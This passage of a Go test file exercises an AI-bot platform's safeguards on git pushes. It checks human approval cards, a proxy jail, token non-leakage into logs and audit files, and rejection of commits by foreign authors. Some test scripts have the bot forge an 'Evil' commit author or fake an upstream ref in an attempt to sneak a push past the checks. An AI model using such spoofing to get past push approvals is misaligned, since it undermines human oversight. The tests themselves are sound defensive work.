			if job.Status != store.JobExited || job.ExitCode == nil || *job.ExitCode != 0 || !strings.Contains(log, "git push sent") || !strings.Contains(log, "PUSH_DONE") {
				t.Fatalf("job %+v\n%s", job, log)
			}
			return
		}
		if strings.Contains(log, "PUSH_DONE") || !strings.Contains(log, "git push denied") {
			t.Fatalf("job %+v\n%s", job, log)
		}
	}
	t.Run("idle http approve", func(t *testing.T) { decideIdle(t, permission.AllowOnce) })
	t.Run("idle http deny", func(t *testing.T) { decideIdle(t, permission.Deny) })
}

func approveGitPush(app *App, botID string) <-chan error {
	errc := make(chan error, 1)
	go func() {
		defer close(errc)
		deadline := time.Now().Add(15 * time.Second)
		for time.Now().Before(deadline) {
			list := app.perm.Pending(botID)
			if len(list) > 0 {
				id, _ := list[0]["id"].(string)
				runID, _ := list[0]["run_id"].(string)
				if list[0]["tool"] != "git_push" {
					errc <- fmt.Errorf("card tool %#v", list[0]["tool"])
					return
				}
				if app.writeProxyUp() {
					errc <- errors.New("write proxy reachable before approval")
					return
				}
				sock := app.gitHubReadSock(botID)
				if sock == "" {
					errc <- errors.New("read socket missing before approval")
					return
				}
				client := &http.Client{Transport: &http.Transport{
					Dial: func(network, addr string) (net.Conn, error) {
						return net.Dial("unix", sock)
					},
				}}
				req, rerr := http.NewRequest(http.MethodPost, "http://proxy/github/acme/widgets.git/git-receive-pack", strings.NewReader("0000"))
				if rerr != nil {
					errc <- rerr
					return
				}
				res, rerr := client.Do(req)
				if rerr != nil {
					errc <- rerr
					return
				}
				body, _ := io.ReadAll(res.Body)
				res.Body.Close()
				if res.StatusCode != http.StatusForbidden || strings.Contains(string(body), pushSecret) {
					errc <- fmt.Errorf("jail receive-pack status %d body %q", res.StatusCode, body)
					return
				}
				if err := app.perm.DecideFor(botID, runID, id, permission.AllowOnce); err != nil {
					errc <- err
				}
				return
			}
			time.Sleep(15 * time.Millisecond)
		}
		errc <- errors.New("approval card did not appear")
	}()
	return errc
}

func assertNoPushSecret(t *testing.T, app *App, auditPath, toolOut, logs string) {
	t.Helper()
	if strings.Contains(toolOut, pushSecret) {
		t.Fatalf("token in tool output:\n%s", toolOut)
	}
	if strings.Contains(logs, pushSecret) {
		t.Fatal("token in the event log")
	}
	raw := readAudit(t, auditPath)
	if strings.Contains(raw, pushSecret) || strings.Contains(raw, "Bearer") {
		t.Fatalf("token in audit:\n%s", raw)
	}
	cmd := exec.Command("grep", "-R", "-F", "-q", pushSecret, app.ws)
	if err := cmd.Run(); err == nil {
		t.Fatal("token in the workspace mount")
	}
}

func killPushClients() (int, []string) {
	var seen []string
	n := 0
	for _, pid := range descendantPIDs(os.Getpid()) {
		b, err := os.ReadFile("/proc/" + strconv.Itoa(pid) + "/cmdline")
		if err != nil {
			continue
		}
		line := strconv.Itoa(pid) + " " + strings.ReplaceAll(string(b), "\x00", " ")
		if len(seen) < 40 {
			seen = append(seen, line)
		}
		if !strings.Contains(string(b), "push.sock") {
			continue
		}
		_ = syscall.Kill(pid, syscall.SIGKILL)
		n++
	}
	return n, seen
}

func descendantPIDs(root int) []int {
	children := map[int][]int{}
	ents, err := os.ReadDir("/proc")
	if err != nil {
		return nil
	}
	for _, ent := range ents {
		pid, err := strconv.Atoi(ent.Name())
		if err != nil || pid <= 1 {
			continue
		}
		ppid := procPPID(pid)
		if ppid > 0 {
			children[ppid] = append(children[ppid], pid)
		}
	}
	var out []int
	stack := append([]int{}, children[root]...)
	seen := map[int]bool{root: true}
	for len(stack) > 0 {
		pid := stack[len(stack)-1]
		stack = stack[:len(stack)-1]
		if pid <= 1 || seen[pid] {
			continue
		}
		seen[pid] = true
		out = append(out, pid)
		stack = append(stack, children[pid]...)
	}
	return out
}

func procPPID(pid int) int {
	b, err := os.ReadFile("/proc/" + strconv.Itoa(pid) + "/status")
	if err != nil {
		return 0
	}
	for _, line := range strings.Split(string(b), "\n") {
		if !strings.HasPrefix(line, "PPid:") {
			continue
		}
		n, err := strconv.Atoi(strings.TrimSpace(strings.TrimPrefix(line, "PPid:")))
		if err != nil || n <= 0 {
			return 0
		}
		return n
	}
	return 0
}

func readAudit(t *testing.T, path string) string {
	t.Helper()
	b, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func gitOK(t *testing.T, args ...string) string {
	t.Helper()
	cmd := exec.Command("git", args...)
	cmd.Env = append(os.Environ(), "GIT_CONFIG_GLOBAL=/dev/null", "GIT_CONFIG_NOSYSTEM=1", "GIT_TERMINAL_PROMPT=0")
	b, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("git %s: %v %s", strings.Join(args, " "), err, b)
	}
	return string(b)
}

func logBody(t *testing.T, base string) string {
	t.Helper()
	_, b := do(t, "GET", base+"/api/logs", nil, "")
	return string(b)
}

func TestGitPushAuthorRange(t *testing.T) {
	for _, bin := range []string{"git", "bwrap", "gcc"} {
		if _, err := exec.LookPath(bin); err != nil {
			t.Fatalf("%s is required", bin)
		}
	}
	bare := t.TempDir()
	gitOK(t, "init", "--bare", bare)
	gitOK(t, "-C", bare, "symbolic-ref", "HEAD", "refs/heads/main")
	seed := t.TempDir()
	gitOK(t, "-C", seed, "init", "-b", "main")
	if err := os.WriteFile(filepath.Join(seed, "readme.txt"), []byte("human\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	gitEnv(t, seed, []string{
		"GIT_AUTHOR_NAME=Human", "GIT_AUTHOR_EMAIL=human@example.com",
		"GIT_COMMITTER_NAME=Human", "GIT_COMMITTER_EMAIL=human@example.com",
	}, "add", "readme.txt")
	gitEnv(t, seed, []string{
		"GIT_AUTHOR_NAME=Human", "GIT_AUTHOR_EMAIL=human@example.com",
		"GIT_COMMITTER_NAME=Human", "GIT_COMMITTER_EMAIL=human@example.com",
	}, "commit", "-m", "human-main")
	gitOK(t, "-C", seed, "remote", "add", "origin", bare)
	gitOK(t, "-C", seed, "push", "origin", "HEAD:refs/heads/main")

	var packs atomic.Int32
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.Method == http.MethodGet && strings.HasSuffix(r.URL.Path, "/info/refs"):
			w.Header().Set("Content-Type", "application/x-git-receive-pack-advertisement")
			w.Header().Set("Cache-Control", "no-cache")
			pkt := "# service=git-receive-pack\n"
			fmt.Fprintf(w, "%04x%s0000", len(pkt)+4, pkt)
			cmd := exec.Command("git", "receive-pack", "--stateless-rpc", "--advertise-refs", bare)
			cmd.Stdout = w
			_ = cmd.Run()
		case r.Method == http.MethodPost && strings.HasSuffix(r.URL.Path, "/git-receive-pack"):
			packs.Add(1)
			w.Header().Set("Content-Type", "application/x-git-receive-pack-result")
			cmd := exec.Command("git", "receive-pack", "--stateless-rpc", bare)
			cmd.Stdin = r.Body
			cmd.Stdout = w
			_ = cmd.Run()
		case r.Method == http.MethodGet && r.URL.Path == "/repos/acme/widgets":
			w.Header().Set("Content-Type", "application/json")
			io.WriteString(w, `{"default_branch":"main"}`)
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(upstream.Close)
	prev := readGitHubToken
	readGitHubToken = func(string) (string, error) { return pushSecret, nil }
	t.Cleanup(func() { readGitHubToken = prev })

	app := newApp(t, "", fakeModel{fn: func(model.ChatRequest) (model.ChatResponse, error) {
		return model.ChatResponse{Content: "no"}, nil
	}})
	app.githubGitBase = upstream.URL
	app.githubAPIBase = upstream.URL
	app.editPol(func(p *policy.Policy) { p.GitHub.Repos = []string{"acme/widgets"} })
	app.editPol(func(p *policy.Policy) { p.GitHub.TokenFile = filepath.Join(t.TempDir(), "github.token") })
	if err := os.WriteFile(app.pol().GitHub.TokenFile, []byte(pushSecret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	app.editPol(func(p *policy.Policy) { p.UIPrompts = true })
	app.editPol(func(p *policy.Policy) { p.PromptTimeout = 20 * time.Second })
	auditPath := filepath.Join(t.TempDir(), "audit.log")
	lg, err := audit.Open(auditPath)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = lg.Close() })
	app.audit = lg
	var evals atomic.Int32
	app.perm.AddHook(func(req permission.Request) permission.HookResult {
		if req.Tool == "git_push" {
			evals.Add(1)
		}
		return permission.HookResult{}
	})
	srv := serve(t, app)
	bot := createGrantedBot(t, srv.URL, "Ada", []string{"git", "github"})
	res, b := do(t, "PATCH", srv.URL+"/api/bots/"+bot.ID, map[string]any{"github_allow": []string{"acme/widgets"}}, "")
	if res.StatusCode != 200 {
		t.Fatalf("allow %d %s", res.StatusCode, b)
	}
	root := app.botWorkspace(bot.ID)
	if err := os.MkdirAll(filepath.Join(root, "runs"), 0o755); err != nil {
		t.Fatal(err)
	}
	ada := []string{
		"GIT_AUTHOR_NAME=Ada", "GIT_AUTHOR_EMAIL=Ada@users.noreply.github.com",
		"GIT_COMMITTER_NAME=Ada", "GIT_COMMITTER_EMAIL=Ada@users.noreply.github.com",
	}
	human := []string{
		"GIT_AUTHOR_NAME=Human", "GIT_AUTHOR_EMAIL=human@example.com",
		"GIT_COMMITTER_NAME=Human", "GIT_COMMITTER_EMAIL=human@example.com",
	}
	run := func(t *testing.T, command string, approve bool) (string, error) {
		t.Helper()
		var done <-chan error
		if approve {
			done = approveGitPush(app, bot.ID)
		}
		out, err := app.dispatchTool(t.Context(), bot, "run_shell", map[string]any{"command": command})
		if done != nil {
			if aerr := <-done; aerr != nil {
				t.Error(aerr)
			}
		}
		return out, err
	}

	t.Run("new branch over human history", func(t *testing.T) {
		sub := filepath.Join(root, "runs", "a")
		gitOK(t, "clone", bare, sub)
		beforeE, beforeP := evals.Load(), packs.Load()
		out, err := run(t, `set -e
cd runs/a
git checkout -b feature-a
echo bot >> readme.txt
git add readme.txt
git commit -m bot-a
git push https://github.com/acme/widgets.git feature-a
echo PUSH_DONE
`, true)
		if err != nil || !strings.Contains(out, "git push sent") || !strings.Contains(out, "PUSH_DONE") {
			t.Fatalf("send: %v\n%s", err, out)
		}
		if evals.Load() <= beforeE || packs.Load() <= beforeP {
			t.Fatalf("evals %d packs %d", evals.Load(), packs.Load())
		}
		if strings.Contains(out, "proxy unavailable") {
			t.Fatalf("proxy unavailable:\n%s", out)
		}
	})
	t.Run("foreign commit on new branch", func(t *testing.T) {
		sub := filepath.Join(root, "runs", "b")
		gitOK(t, "clone", bare, sub)
		beforeE, beforeP := evals.Load(), packs.Load()
		out, err := run(t, `set -e
cd runs/b
git checkout -b feature-b
echo bot >> readme.txt
git add readme.txt
GIT_AUTHOR_NAME=Evil GIT_AUTHOR_EMAIL=evil@evil.example GIT_COMMITTER_NAME=Evil GIT_COMMITTER_EMAIL=evil@evil.example git commit -m evil-b
git push https://github.com/acme/widgets.git feature-b
echo PUSH_DONE
`, false)
		if err == nil || strings.Contains(out, "PUSH_DONE") || strings.Contains(out, "git push sent") {
			t.Fatalf("sent: %v\n%s", err, out)
		}
		if strings.Contains(out, "proxy unavailable") || !strings.Contains(out, "author") {
			t.Fatalf("reason:\n%s", out)
		}
		if evals.Load() != beforeE || packs.Load() != beforeP {
			t.Fatalf("evals %d->%d packs %d->%d", beforeE, evals.Load(), beforeP, packs.Load())
		}
	})
	t.Run("merge newer upstream", func(t *testing.T) {
		sub := filepath.Join(root, "runs", "c")
		gitOK(t, "clone", bare, sub)
		gitOK(t, "-C", sub, "checkout", "-b", "feature-c")
		if err := os.WriteFile(filepath.Join(sub, "bot.txt"), []byte("bot\n"), 0o644); err != nil {
			t.Fatal(err)
		}
		gitEnv(t, sub, ada, "add", "bot.txt")
		gitEnv(t, sub, ada, "commit", "-m", "bot-c")
		gitOK(t, "-C", sub, "push", "origin", "HEAD:refs/heads/feature-c")
		gitOK(t, "-C", sub, "checkout", "main")
		if err := os.WriteFile(filepath.Join(sub, "readme.txt"), []byte("human-2\n"), 0o644); err != nil {
			t.Fatal(err)
		}
		gitEnv(t, sub, human, "add", "readme.txt")
		gitEnv(t, sub, human, "commit", "-m", "human-2")
		gitOK(t, "-C", sub, "push", "origin", "HEAD:refs/heads/main")
		gitOK(t, "-C", sub, "checkout", "feature-c")
		gitEnv(t, sub, ada, "merge", "--no-ff", "main", "-m", "merge-main")
		beforeE, beforeP := evals.Load(), packs.Load()
		out, err := run(t, `set -e
cd runs/c
git push https://github.com/acme/widgets.git feature-c
echo PUSH_DONE
`, true)
		if err != nil || !strings.Contains(out, "git push sent") || !strings.Contains(out, "PUSH_DONE") {
			t.Fatalf("merge push: %v\n%s", err, out)
		}
		if strings.Contains(out, "proxy unavailable") || evals.Load() <= beforeE || packs.Load() <= beforeP {
			t.Fatalf("evals %d packs %d\n%s", evals.Load(), packs.Load(), out)
		}
	})
	t.Run("local remote ref is not upstream", func(t *testing.T) {
		beforeE, beforeP := evals.Load(), packs.Load()
		out, err := run(t, `set -e
mkdir -p runs/d
cd runs/d
git init
git checkout -b feature-d
echo bad > readme.txt
git add readme.txt
GIT_AUTHOR_NAME=Evil GIT_AUTHOR_EMAIL=evil@evil.example GIT_COMMITTER_NAME=Evil GIT_COMMITTER_EMAIL=evil@evil.example git commit -m evil-d
git update-ref refs/remotes/origin/main HEAD
git push https://github.com/acme/widgets.git feature-d
echo PUSH_DONE
`, false)
		if err == nil || strings.Contains(out, "PUSH_DONE") || strings.Contains(out, "git push sent") {
			t.Fatalf("sent: %v\n%s", err, out)
		}
		if strings.Contains(out, "proxy unavailable") || !strings.Contains(out, "author") {
			t.Fatalf("reason:\n%s", out)
		}
		if evals.Load() != beforeE || packs.Load() != beforeP {
			t.Fatalf("evals %d->%d packs %d->%d", beforeE, evals.Load(), beforeP, packs.Load())
		}
	})
}

func gitEnv(t *testing.T, dir string, env []string, args ...string) {
	t.Helper()
	cmd := exec.Command("git", append([]string{"-C", dir}, args...)...)
	cmd.Env = append(os.Environ(),
		"GIT_CONFIG_GLOBAL=/dev/null",
		"GIT_CONFIG_NOSYSTEM=1",
		"GIT_TERMINAL_PROMPT=0",
	)
	cmd.Env = append(cmd.Env, env...)
	b, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("git %s: %v %s", strings.Join(args, " "), err, b)
	}
}
